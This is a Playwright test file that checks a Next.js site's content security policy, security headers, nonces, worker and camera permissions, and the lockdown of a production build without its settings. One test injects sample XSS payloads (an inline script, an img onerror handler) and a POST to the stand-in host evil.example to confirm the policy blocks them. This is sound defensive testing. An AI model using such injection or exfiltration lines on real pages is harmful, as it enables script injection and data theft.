import { spawn } from "node:child_process";
import { createServer, type AddressInfo } from "node:net";
import { expect, test, type Page } from "@playwright/test";
import { DESK, member } from "./desk";

declare global {
  interface Window { refused: string[]; ran?: boolean; next?: { router: { push(to: string): void } } }
}
/** Notes everything the content policy stops on the page. */
const watch = (page: Page) =>
  page.addInitScript(() => {
    window.refused = [];
    document.addEventListener("securitypolicyviolation", (e) => window.refused.push(`${e.effectiveDirective} ${e.blockedURI} ${e.sourceFile}:${e.lineNumber}`));
  });
const clean = async (page: Page) => expect(await page.evaluate(() => window.refused), page.url()).toEqual([]);

test("every public page keeps working under its policy", async ({ page, request }) => {
  await watch(page);
  const errors: string[] = [];
  page.on("pageerror", (error) => errors.push(`${page.url()} ${error.message}`));
  const sitemap = await (await request.get("/sitemap.xml")).text();
  const paths = Array.from(sitemap.matchAll(/<loc>([^<]+)<\/loc>/g), (m) => new URL(m[1]).pathname);
  // The guides share one template: two of them stand for the rest here, launch.spec.ts opens them all.
  const guides = paths.filter((p) => p.startsWith("/guide/"));
  for (const path of [...paths.filter((p) => !p.startsWith("/guide/")), ...guides.slice(0, 2), "/booking/status"]) {
    const response = (await page.goto(path))!;
    const headers = response.headers();
    expect(headers["content-security-policy"], path).toContain("frame-ancestors 'none'");
    expect([headers["x-content-type-options"], headers["x-frame-options"], headers["referrer-policy"], headers["x-powered-by"]], path).toEqual(["nosniff", "DENY", "strict-origin-when-cross-origin", undefined]);
    expect(headers["permissions-policy"]).toContain("camera=(self)");
    await page.evaluate(async () => { for (let y = 0; y < document.body.scrollHeight; y += innerHeight) { scrollTo(0, y); await new Promise((r) => setTimeout(r, 40)); } });
    await clean(page);
  }
  expect(errors).toEqual([]);
});

test("a script put into a page by somebody else does not run", async ({ browser, viewport }) => {
  const { page } = await member(browser, { viewport });
  await watch(page);
  const attack = () => page.evaluate(async () => {
    delete window.ran;
    const inline = document.createElement("script");
    inline.textContent = "window.ran = true";
    document.body.append(inline);
    const box = document.createElement("div");
    box.innerHTML = '<img src="/none.png" onerror="window.ran = true">';
    document.body.append(box);
    await new Promise((r) => setTimeout(r, 400));
    const sent = await fetch("https://evil.example/", { method: "POST", mode: "no-cors", body: "x" }).then(() => true, () => false);
    return { ran: window.ran ?? false, sent };
  });
  for (const path of ["/admin", "/admin/access", "/admin/quote", "/admin/manuals", "/admin/journal", "/admin/vehicles", "/admin/bookings", "/admin/marketing", "/admin/stock", "/admin/join", "/post"]) {
    const response = (await page.goto(`${DESK}${path}`, { waitUntil: "networkidle" }))!;
    expect(response.headers()["content-security-policy"], path).toMatch(/script-src 'self' 'nonce-[^']+' 'wasm-unsafe-eval';/);
    await clean(page);
    expect(await attack(), path).toEqual({ ran: false, sent: false });
  }
  // Addresses under them that do not exist are covered too.
  for (const path of ["/admin/none", "/post/none"]) expect((await page.request.get(`${DESK}${path}`)).headers()["content-security-policy"], path).toContain("'nonce-");
  // Written into the page on its way out, as a hole in the site would do it.
  await page.route("**/admin/join", async (route) => {
    const response = await route.fetch();
    await route.fulfill({ response, body: (await response.text()).replace("</body>", '<script>window.ran = true</script><script src="data:text/javascript,window.ran=true"></script><img src="/none.png" onerror="window.ran = true"></body>') });
  });
  await page.goto(`${DESK}/admin/join`, { waitUntil: "networkidle" });
  expect(await page.evaluate(() => [window.ran ?? false, window.refused.length >= 3])).toEqual([false, true]);
  // Two visits, two nonces.
  const [a, b] = await Promise.all([1, 2].map(async () => /'nonce-([^']+)'/.exec((await page.request.get(`${DESK}/admin`)).headers()["content-security-policy"])![1]));
  expect(a).not.toBe(b);
});

test("the owner's pages bring their own policy after a visit that began elsewhere, once", async ({ page }) => {
  let documents = 0;
  page.on("response", (r) => { if (r.request().resourceType() === "document") documents++; });
  await page.goto(`${DESK}/about`);
  await page.waitForFunction(() => Boolean(window.next?.router));
  await page.evaluate(() => window.next!.router.push("/admin"));
  await expect(page.getByRole("button", { name: "刷臉或按指紋登入" })).toBeVisible();
  await expect.poll(() => page.evaluate(() => Boolean(document.querySelector("script[nonce]")))).toBe(true);
  await page.waitForTimeout(500);
  expect(documents).toBe(2);
});

test("workers from this site run, and the camera and passkeys stay allowed for it", async ({ page, context }) => {
  await context.route("**/test-worker.js", (route) => route.fulfill({ contentType: "text/javascript", body: "postMessage('here')" }));
  await watch(page);
  for (const path of ["/", "/admin/quote"]) {
    await page.goto(`${DESK}${path}`);
    const heard = await page.evaluate(async () => {
      const hear = (url: string) => new Promise((done) => { const w = new Worker(url); w.onmessage = (e) => done(e.data); w.onerror = () => done("refused"); });
      return [await hear("/test-worker.js"), await hear(URL.createObjectURL(new Blob(["postMessage('here')"], { type: "text/javascript" })))];
    });
    expect(heard, path).toEqual(["here", "here"]);
    expect(await page.evaluate(() => ["camera", "publickey-credentials-get", "publickey-credentials-create", "microphone", "geolocation"].map((f) => (document as unknown as { featurePolicy: { allowsFeature(f: string): boolean } }).featurePolicy.allowsFeature(f)))).toEqual([true, true, true, false, false]);
    await clean(page);
  }
});

test("without its settings a production build has no way in, demo included", async ({ page, request }) => {
  const port = await new Promise<number>((resolve) => {
    const probe = createServer().listen(0, "127.0.0.1", () => {
      const { port } = probe.address() as AddressInfo;
      probe.close(() => resolve(port));
    });
  });
  const site = `http://127.0.0.1:${port}`;
  const server = spawn(process.execPath, ["node_modules/next/dist/bin/next", "start", "--hostname", "127.0.0.1", "--port", String(port)], {
    stdio: "ignore",
    // A preview deployment with every old switch on, and somebody trying to call it development.
    env: { ...process.env, NODE_ENV: "development", VERCEL_ENV: "preview", DEMO_PAGES_ENABLED: "true", JOURNAL_ADMIN_TOKEN: "old", ADMIN_RP_ID: "", ADMIN_ORIGIN: "", SUPABASE_URL: "", SUPABASE_SERVICE_ROLE_KEY: "" } as NodeJS.ProcessEnv,
  });
  try {
    await expect.poll(() => request.get(`${site}/robots.txt`).then((r) => r.status(), () => 0), { timeout: 30_000 }).toBe(200);
    expect(await (await request.get(`${site}/api/admin/session`)).json()).toMatchObject({ signedIn: false, mode: "unavailable" });
    const demo = await request.post(`${site}/api/admin/session`, { headers: { origin: site }, data: { action: "demo" } });
    expect([demo.status(), demo.headers()["set-cookie"]]).toEqual([503, undefined]);
    expect((await request.post(`${site}/api/demo/line`, { headers: { origin: site }, data: { action: "login" } })).status()).toBe(404);
    for (const path of ["/garage", "/orders", "/tech", "/workshop", "/line", "/admin/orders", "/admin/insights"]) expect((await request.get(`${site}${path}`)).status(), path).toBe(404);
    for (const path of ["/api/admin/journal", "/api/admin/vehicles", "/api/admin/access"]) expect((await request.get(`${site}${path}`, { headers: { authorization: "Bearer old" } })).status(), path).toBe(503);
    await page.goto(`${site}/admin`);
    await expect(page.getByText("後台還沒有啟用。")).toBeVisible();
    await expect(page.getByRole("button", { name: /登入/ })).toHaveCount(0);
  } finally {
    server.kill();
  }
});
